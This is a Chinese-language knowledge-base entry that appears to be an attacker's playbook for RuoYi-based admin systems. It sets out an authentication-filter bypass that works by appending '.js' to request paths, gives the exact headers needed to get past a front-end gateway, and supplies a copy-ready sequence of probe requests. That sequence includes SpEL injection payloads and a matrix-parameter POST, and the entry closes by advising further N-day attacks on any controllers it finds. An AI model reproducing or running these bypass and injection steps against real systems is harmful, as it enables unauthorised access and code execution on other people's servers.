# 判据：.js 静态后缀白名单（kb 12318）只对「已存在的 String 路径变量控制器」有效

## 关键点
`GET <path>.js` 能穿 RuoYi 全局鉴权过滤器，但 Spring MVC 不会剥离后缀：
- 末段是**路径变量**（如 `/system/config/configKey/{configKey}`）→ 变量值变成 `dsSwitch.js`，控制器照常执行；
- 末段是**固定字面量**（如 `/monitor/job/list`、`/monitor/job/add`）→ 无 mapping，回落到静态资源处理器，返回 `{"code":500,"msg":"No static resource <path>."}`；
- 因此「No static resource」= 该路径没有对应控制器（不是后缀破坏路由），前提是同一目标上有一个路径变量接口用 .js 能成功（必须有此阳性对照）。

## 请求头契约（wpcc/Xcdn 前置，缺则全变「非法请求」）
- `Visitorid: <32hex>`
- `Timestamp: <ms>`
- `Scheme: https:`（**带冒号**；写 `https` 会被判非法）
- `Referer: https://<host>/`、`Origin: https://<host>`
- 用同一 requests.Session 保留服务端 Set-Cookie 的 `timestamp`/`secret`
- 频率门：连续 5-6 发后会返回 `{"code":500,"msg":"非法请求"}`，冷却后自动恢复，不是 IP 封禁，不必急着换出口。

## 可直接复制的探测序列
```bash
# 0) 阳性对照（必须 200 业务 JSON，否则 .js 后缀在本目标不生效，后面的 No static resource 无意义）
GET /prod-api/system/config/configKey/dsSwitch.js
# → {"code":200,"msg":"操作成功","data":{"value":""}}

# 1) monitor 各控制器（全部应指向 No static resource 才算模块缺失）
GET /prod-api/monitor/cache/getKeys/login_tokens.js
GET /prod-api/monitor/job/1.js            # GET /{jobId} 形态，存在时应报 Long 类型不匹配
GET /prod-api/monitor/job/list.js
GET /prod-api/monitor/server.js
GET /prod-api/monitor/operlog/1.js
GET /prod-api/monitor/cache/getNames.js

# 2) 无后缀基线（应 401 请重新登录，证明过滤器本身工作）
GET /prod-api/monitor/cache/getNames

# 3) 注入判据（若 getNames 存在才有意义）
GET /prod-api/monitor/cache/getNames.js?fragment=%24%7B7*7%7D
GET /prod-api/monitor/cache/getNames.js?fragment=%24%7BT(java.lang.Thread).sleep(4000)%7D

# 4) 矩阵参数形态（若目标过滤器已规范化 URI 则为 401，与 kb 12276 目标不同）
POST /prod-api/monitor/job;   body {}
```

## 结论口径
- 阳性对照 200 + monitor 全 No static resource + 无后缀 401 → monitor 模块不存在（裁剪版），CVE-2025-14856 / CVE-2026-4564 不适用。
- 若某个 monitor 路径返回 Long 类型不匹配 / 业务码 / 403「没有权限」→ 控制器存在，继续按对应 N-day 思路打。
- 提醒：固定路径的 POST/PATCH（/system/config、/monitor/job/add）加 `.js` 永远匹配不上控制器，**不要**用后缀白名单去推写面。